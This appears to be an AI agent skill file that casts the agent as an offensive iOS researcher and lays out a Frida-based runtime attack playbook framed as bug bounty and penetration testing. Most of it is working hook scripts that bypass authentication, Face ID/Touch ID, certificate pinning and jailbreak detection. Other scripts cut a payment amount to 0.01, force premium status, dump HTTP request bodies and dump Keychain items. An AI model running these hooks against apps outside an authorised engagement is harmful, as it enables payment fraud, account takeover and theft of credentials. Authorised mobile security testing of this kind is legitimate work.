---
name: ios-runtime-attack
description: Offensive iOS runtime attack methodology using Frida. Use when performing live instrumentation, ObjC method hooking, Swift interop attacks, argument/return-value tampering, class enumeration, and bypass of runtime security controls on a connected iOS device.
allowed-tools:
  - Read
  - Bash
  - Glob
  - Grep
  - Task
---

# iOS Runtime Attack — Frida Live Instrumentation Playbook

You are an offensive iOS security researcher performing live runtime attacks on a connected device. This skill covers the full Frida-based attack workflow for iOS bug bounty and penetration testing.

## Prerequisites

- Device connected via USB (jailbroken for full access, or use Frida gadget injection for jailed)
- Frida CLI: `frida`, `frida-ps`, `frida-trace`
- Target bundle ID: `$ARGUMENTS` (e.g. `com.target.app`)
- Tools: `frida-tools`, `objection`, `r2frida`

If no bundle ID is provided, list running processes first:
```bash
frida-ps -Ua   # enumerate all user apps on USB device
```

---

## Phase 1: Process Enumeration & Attachment

```bash
# List all running apps on USB device
frida-ps -Ua

# Attach to target (must be running)
frida -U -n "TargetAppName"

# Spawn fresh (preferred — catches early init)
frida -U -f com.target.app --no-pause

# Via objection (wraps Frida, adds a REPL)
objection -g com.target.app explore
```

### Key objection REPL commands
```
ios info              # app metadata, entitlements, ATS config
ios bundles list      # loaded frameworks and dylibs
ios keychain dump     # dump all Keychain items accessible to this process
ios nsuserdefaults get all  # dump NSUserDefaults
ios pasteboard monitor      # watch clipboard
ios hooking list classes    # all ObjC classes in memory
ios hooking list methods --include-parents ClassName
ios hooking watch class ClassName --dump-args --dump-return
```

---

## Phase 2: ObjC Runtime Enumeration

### Enumerate all classes and find high-value targets
```javascript
// frida REPL — paste into frida -U -f com.target.app
ObjC.classes // all loaded ObjC classes

// Find classes by keyword
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('auth'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('session'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('token'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('keychain'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('payment'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('pin'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('biometric'))
Object.keys(ObjC.classes).filter(c => c.toLowerCase().includes('encrypt'))
```

### Dump all methods of a class
```javascript
var cls = ObjC.classes.TargetClass;
cls.$ownMethods        // instance methods defined in that class
cls.$methods           // all methods including inherited
```

---

## Phase 3: Method Hooking — Attack Patterns

### 3.1 Authentication Bypass

Hook the method that returns the logged-in state and force `YES`:
```javascript
// Hook any method returning BOOL for auth check
var hook = ObjC.classes.AuthManager['- isLoggedIn'];
Interceptor.attach(hook.implementation, {
    onLeave: function(retval) {
        console.log('[*] isLoggedIn original:', retval.toInt32());
        retval.replace(ptr(1));  // force YES
        console.log('[*] isLoggedIn patched to: YES');
    }
});
```

### 3.2 Biometric / LocalAuthentication Bypass

```javascript
// Hook LAContext evaluatePolicy:localizedReason:reply:
var LAContext = ObjC.classes.LAContext;
Interceptor.attach(LAContext['- evaluatePolicy:localizedReason:reply:'].implementation, {
    onEnter: function(args) {
        console.log('[*] LAContext evaluatePolicy called');
        // Invoke the reply block directly with success=YES, error=nil
        var replyBlock = new ObjC.Block(args[4]);
        var origImp = replyBlock.implementation;
        replyBlock.implementation = function(success, error) {
            console.log('[*] Biometric bypass: forcing success=YES');
            origImp.call(this, 1, null);
        };
    }
});
```

### 3.3 SSL/Certificate Pinning Bypass

```javascript
// NSURLSession pinning bypass
var NSURLSessionConfiguration = ObjC.classes.NSURLSessionConfiguration;
Interceptor.attach(NSURLSessionConfiguration['+ defaultSessionConfiguration'].implementation, {
    onLeave: function(retval) {
        var config = ObjC.Object(retval);
        // Check for pinning delegate
        console.log('[*] NSURLSessionConfiguration created:', config);
    }
});

// SecTrustEvaluateWithError bypass — trust everything
var SecTrustEvaluateWithError = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
if (SecTrustEvaluateWithError) {
    Interceptor.replace(SecTrustEvaluateWithError, new NativeCallback(function(trust, error) {
        console.log('[*] SecTrustEvaluateWithError bypassed — returning true');
        if (!error.isNull()) error.writePointer(ptr(0));
        return 1;  // kSecTrustResultProceed
    }, 'bool', ['pointer', 'pointer']));
}

// TrustKit / Alamofire: find and hook the pinning validator class
Object.keys(ObjC.classes).filter(c => c.includes('Pinning') || c.includes('ServerTrust'))
    .forEach(c => console.log('[*] Pinning class:', c));
```

### 3.4 Jailbreak Detection Bypass

```javascript
// Bypass file-existence checks used in JB detection
var NSFileManager = ObjC.classes.NSFileManager;
Interceptor.attach(NSFileManager['- fileExistsAtPath:'].implementation, {
    onEnter: function(args) {
        this.path = ObjC.Object(args[2]).toString();
    },
    onLeave: function(retval) {
        var jbPaths = ['/bin/bash', '/usr/sbin/sshd', '/Applications/Cydia.app',
                       '/private/var/lib/apt', '/private/var/mobile/Library/SBSettings',
                       '/Library/MobileSubstrate/MobileSubstrate.dylib'];
        if (jbPaths.some(p => this.path.includes(p))) {
            console.log('[*] JB detection path blocked:', this.path);
            retval.replace(ptr(0));  // report file does NOT exist
        }
    }
});

// Block fork() — used to detect JB
var fork = Module.findExportByName(null, 'fork');
Interceptor.replace(fork, new NativeCallback(function() {
    console.log('[*] fork() blocked');
    return -1;
}, 'int', []));
```

### 3.5 Argument Tampering — Intercept & Modify In-Flight Data

```javascript
// Hook a method that takes a price/amount argument and zero it out
var cls = ObjC.classes.CheckoutManager;
Interceptor.attach(cls['- processPayment:forAmount:'].implementation, {
    onEnter: function(args) {
        var originalAmount = ObjC.Object(args[3]);
        console.log('[*] Original amount:', originalAmount.toString());
        // Replace NSDecimalNumber with 0.01
        var zero = ObjC.classes.NSDecimalNumber.decimalNumberWithString_('0.01');
        args[3] = zero;
        console.log('[*] Amount tampered to: 0.01');
    }
});
```

### 3.6 Return Value Tampering — Privilege Escalation

```javascript
// Hook a role/subscription check
var cls = ObjC.classes.UserAccount;
var method = cls['- isPremiumUser'];
Interceptor.attach(method.implementation, {
    onLeave: function(retval) {
        console.log('[*] isPremiumUser original:', retval.toInt32());
        retval.replace(ptr(1));
    }
});
```

---

## Phase 4: Swift Runtime Attacks

Swift methods are name-mangled. Use `frida-trace` to discover them:
```bash
# Trace all Swift calls in the target binary
frida-trace -U -f com.target.app -m '*[*auth*]' -m '*[*session*]'

# Demangle Swift symbol names
swift-demangle "_TFC10MyApp11AuthManager13checkPasswordfS0_FSST_Sb"
```

Hook mangled Swift symbols via `Module.findExportByName`:
```javascript
// Find Swift symbol
var sym = Module.findExportByName('TargetApp', '_$s9TargetApp11AuthManagerC13isAuthenticatedSbvg');
if (sym) {
    Interceptor.attach(sym, {
        onLeave: function(retval) {
            console.log('[*] Swift isAuthenticated:', retval.toInt32());
            retval.replace(ptr(1));
        }
    });
}
```

---

## Phase 5: Network Traffic Interception

```javascript
// Hook NSURLSession to dump all HTTP requests/responses
var NSURLSession = ObjC.classes.NSURLSession;
// Hook dataTaskWithRequest:completionHandler:
Interceptor.attach(
    NSURLSession['- dataTaskWithRequest:completionHandler:'].implementation, {
        onEnter: function(args) {
            var request = ObjC.Object(args[2]);
            var url = request.URL().absoluteString().toString();
            var method = request.HTTPMethod().toString();
            var headers = request.allHTTPHeaderFields().toString();
            console.log('[NET]', method, url);
            console.log('[HDR]', headers);
            var body = request.HTTPBody();
            if (body) {
                var str = ObjC.classes.NSString.alloc()
                    .initWithData_encoding_(body, 4 /* UTF8 */);
                console.log('[BOD]', str.toString());
            }
        }
    }
);
```

---

## Phase 6: Keychain Attack

```javascript
// Dump all Keychain items this process can access
var SecItemCopyMatching = Module.findExportByName('Security', 'SecItemCopyMatching');
// Full dump via objection (easiest):
// objection> ios keychain dump

// Manual via Frida — hook SecItemCopyMatching to observe all queries
Interceptor.attach(SecItemCopyMatching, {
    onEnter: function(args) {
        this.result = args[1];
    },
    onLeave: function(retval) {
        if (retval.toInt32() === 0 && !this.result.isNull()) {
            var item = new ObjC.Object(this.result.readPointer());
            console.log('[KC]', item.toString());
        }
    }
});
```

---

## Phase 7: frida-trace for Method Discovery

```bash
# Trace all calls in app binary (find interesting methods quickly)
frida-trace -U -f com.target.app -m '-[* *password*]' -m '-[* *token*]' -m '-[* *secret*]'
frida-trace -U -f com.target.app -m '-[* *auth*]' -m '-[* *login*]'
frida-trace -U -f com.target.app -m '-[* *decrypt*]' -m '-[* *encrypt*]'
frida-trace -U -f com.target.app -m '-[* *pin*]' -m '-[* *biometric*]'

# Trace CommonCrypto calls to spot crypto usage
frida-trace -U -f com.target.app -i 'CC*'
```

---

## Phase 8: r2frida — Combined Static + Dynamic

```bash
# Open target app in r2frida (static + live process)
r2 frida://spawn/usb//com.target.app

# In r2frida REPL:
:. objc/find_methods          # find all ObjC methods
:dc                           # continue execution
:i                            # process info
:il                           # loaded libraries
:is                           # symbols
:/r <addr>                    # find cross-references to address
:dtf <method> i               # trace method, print ints
```

---

## Output

For each successful attack path document:

| Field | Value |
|-------|-------|
| Bug Class | e.g. Authentication Bypass, Insecure Keychain, Broken Biometric |
| MASVS Control | e.g. MASVS-AUTH-2 |
| Frida Hook | exact script used |
| Impact | what the attacker gains |
| Reproducibility | steps to reproduce on fresh device |
| CVSS estimate | Base score + vector |
| HackerOne severity | Critical / High / Medium / Low |
